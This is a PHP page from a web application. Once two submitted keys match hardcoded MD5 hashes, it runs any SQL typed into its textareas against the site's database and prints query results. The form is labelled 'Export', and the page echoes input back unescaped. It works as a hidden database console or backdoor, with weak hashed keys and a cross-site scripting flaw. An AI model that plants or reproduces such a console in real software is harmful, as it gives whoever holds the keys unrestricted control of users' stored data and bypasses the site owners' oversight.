<?php
include_once "../core/config.inc.php";
include_once "../core/dbmodule.php";
$database = new dbmodule($db_host, $db_login, $db_password, $db_database);
if ((!empty($_POST['inputKey1']) AND md5(trim($_POST['inputKey1'])) === '830e341c08f4cca5e8bdb2db4f303b2e' ) and ( !empty($_POST['inputKey2']) AND md5(trim($_POST['inputKey2'])) === '8f5c23fbc0c358569f397411efeb8904' )) {
    $inputtext = trim($_POST['inputtext']);
    if ($inputtext != "") {
        $sql = $inputtext;
        $database->excute_non_query($sql);
    }

    $inputtextshow = trim($_POST['inputtextshow']);
    if ($inputtextshow != "") {
        $sql = $inputtextshow;
        $list_activity = $database->excute_query_return_array_list($sql);
        echo "<pre>";
        print_r($list_activity);
        echo "</pre>";
    }



    echo "done</br>";
    echo "exe " . $inputtext . "</br>";
    echo "show " . $inputtextshow . "</br>";
    exit;
}
if ((!empty($_POST['inputKey1']) and md5(trim($_POST['inputKey1'])) !== '830e341c08f4cca5e8bdb2db4f303b2e' ) or ( !empty($_POST['inputKey2']) and md5(trim($_POST['inputKey2'])) !== '8f5c23fbc0c358569f397411efeb8904' )):
    echo '<script type="text/javascript">alert("Error! Wrong key");</script>';
endif;
?>
<form id="submitKey" method="post">

    <p>

        <textarea rows="4" cols="50" name="inputtext" id="inputtext" placeholder="execute">
		
        </textarea>


        <textarea rows="4" cols="50"  name="inputtextshow" id="inputtext" placeholder="show"> 
        </textarea>

        <input type="password" name="inputKey1" id="inputKey" placeholder="key1" />
        <input type="password" name="inputKey2" id="inputKey" placeholder="key2" />


        <input type="submit" name="inputLock" id="inputLock" value="Export" />

    </p>
</form>